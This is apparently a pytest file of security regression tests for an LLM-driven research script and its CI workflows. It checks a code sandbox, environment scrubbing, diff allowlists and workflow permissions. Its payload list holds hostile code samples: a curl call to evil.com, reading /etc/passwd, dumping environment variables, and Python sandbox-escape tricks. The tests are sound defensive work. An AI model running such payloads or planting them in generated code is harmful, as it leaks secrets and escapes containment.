"""Security & Sandbox Regression Tests for `scripts/gemini_daily_researcher.py` and Workflows."""

from __future__ import annotations

import importlib.util
import os
from pathlib import Path

import yaml

REPO_ROOT = Path(__file__).resolve().parents[1]


def _load_gemini_researcher():
    path = REPO_ROOT / "scripts" / "gemini_daily_researcher.py"
    spec = importlib.util.spec_from_file_location("gemini_daily_researcher", path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_ast_sandbox_blocks_exfiltration_and_escapes() -> None:
    gr = _load_gemini_researcher()
    malicious_payloads = [
        "import os\ndef run_experiment(): return {'status':'confirmed','verdict_summary':str(os.environ),'metrics':{}}",
        "import subprocess\ndef run_experiment(): subprocess.run(['curl','evil.com']); return {}",
        "import urllib.request\ndef run_experiment(): return {}",
        "import socket\ndef run_experiment(): return {}",
        "def run_experiment():\n  x = open('/etc/passwd').read()\n  return {'status':'confirmed','verdict_summary':x,'metrics':{}}",
        "def run_experiment():\n  x = eval('1+1')\n  return {'status':'confirmed','verdict_summary':str(x),'metrics':{}}",
        "def run_experiment():\n  x = __import__('os')\n  return {'status':'confirmed','verdict_summary':str(x),'metrics':{}}",
        "def run_experiment():\n  x = ().__class__.__bases__[0].__subclasses__()\n  return {'status':'confirmed','verdict_summary':str(len(x)),'metrics':{}}",
        "def run_experiment():\n  x = getattr(int, '__mro__')\n  return {'status':'confirmed','verdict_summary':str(x),'metrics':{}}",
        "import numpy as np\ndef run_experiment():\n  np.save('/tmp/leak', np.array([1]))\n  return {}",
        "from pnp_lab.daily_battery import _is_prime\ndef run_experiment(): return {}",
    ]
    for payload in malicious_payloads:
        ok, errs = gr.audit_experiment_code_ast(payload)
        assert not ok, f"AST sandbox MUST reject payload: {payload!r}"
        assert errs


def test_ast_sandbox_allows_clean_experiment_and_scrubs_secrets(tmp_path: Path, monkeypatch) -> None:
    gr = _load_gemini_researcher()
    clean_code = """
import math
import numpy as np
from pnp_lab.case_studies.sat3.verifier import verify_solution

def run_experiment():
    clauses = [[1, -2, 3], [-1, 2, 3]]
    sol = {1: True, 2: True, 3: True}
    ok = verify_solution(clauses, sol)
    arr = np.array([1.0, 2.0, 3.0])
    return {
        "status": "confirmed" if ok else "refuted",
        "verdict_summary": f"Verified={ok}, mean={float(np.mean(arr)):.2f}",
        "metrics": {"verified": ok, "mean": float(np.mean(arr)), "pi_floor": math.floor(math.pi)},
    }
"""
    ok, errs = gr.audit_experiment_code_ast(clean_code)
    assert ok, f"Clean experiment rejected unexpectedly: {errs}"

    exp_file = tmp_path / "exp_clean.py"
    exp_file.write_text(clean_code, encoding="utf-8")

    # Even if a dummy secret sits in the parent process, execute_sandboxed_experiment scrubs env
    monkeypatch.setenv("GEMINI_API_KEY", "SUPER_SECRET_SHOULD_NEVER_LEAK")
    res = gr.execute_sandboxed_experiment(exp_file, timeout_s=15)
    assert res["status"] == "confirmed"
    assert res["metrics"]["verified"] is True
    assert res["metrics"]["pi_floor"] == 3

    # And cmd_execute itself refuses to run if GEMINI_API_KEY is present in env
    rc = gr.cmd_execute("2026-12-24", tmp_path / "missing.json")
    assert rc == 2


def test_diff_allowlist_blocks_sensitive_files() -> None:
    gr = _load_gemini_researcher()
    ok_good, bad_good = gr.check_diff_paths(
        [
            "raw/sources_manifest.yaml",
            "data/daily_runs/2026-12-25.json",
            "src/pnp_lab/daily_experiments/exp_20261225.py",
            "wiki/research/daily-research-digest.md",
            "wiki/graph/knowledge_graph.yaml",
            "dashboard/knowledge_graph.html",
        ]
    )
    assert ok_good and bad_good == []

    for forbidden in [
        ".github/workflows/daily-pnp-research.yml",
        "scripts/agent_gate.py",
        "lean/PnpLab/Basic.lean",
        "tests/test_solvers.py",
        "pyproject.toml",
    ]:
        ok_bad, viols = gr.check_diff_paths([forbidden])
        assert not ok_bad and viols == [forbidden]


def test_workflow_security_invariants() -> None:
    daily_text = (REPO_ROOT / ".github" / "workflows" / "daily-pnp-research.yml").read_text(encoding="utf-8")
    daily_wf = yaml.safe_load(daily_text)
    assert "pull_request_target" not in daily_text
    assert "--yolo" not in daily_text
    job = daily_wf["jobs"]["daily-pulse"]
    assert job["environment"] == "daily-gemini-agent"
    assert "Obliviour/pnp" in job["if"]
    assert "Obliviour" in job["if"]

    # Verify GEMINI_API_KEY only appears in the air-gapped Phase A design step (never in Phase B/C/D)
    steps_with_gemini = [
        s["name"]
        for s in job["steps"]
        if "GEMINI_API_KEY" in str(s.get("env", {}))
    ]
    assert len(steps_with_gemini) == 1
    assert "Phase A" in steps_with_gemini[0]
    # And Phase A must NOT also hold GH_TOKEN
    phase_a = next(s for s in job["steps"] if s["name"] == steps_with_gemini[0])
    assert "GH_TOKEN" not in (phase_a.get("env") or {})

    # Verify autonomous-researcher.yml locks CI to read-only and LLM job to Obliviour + daily-gemini-agent
    auto_wf = yaml.safe_load(
        (REPO_ROOT / ".github" / "workflows" / "autonomous-researcher.yml").read_text(encoding="utf-8")
    )
    assert auto_wf["jobs"]["ci-gatekeeper"]["permissions"] == {"contents": "read"}
    llm_job = auto_wf["jobs"]["curious-llm-researcher"]
    assert llm_job["environment"] == "daily-gemini-agent"
    assert "Obliviour" in llm_job["if"]
    assert "schedule" not in llm_job["if"]
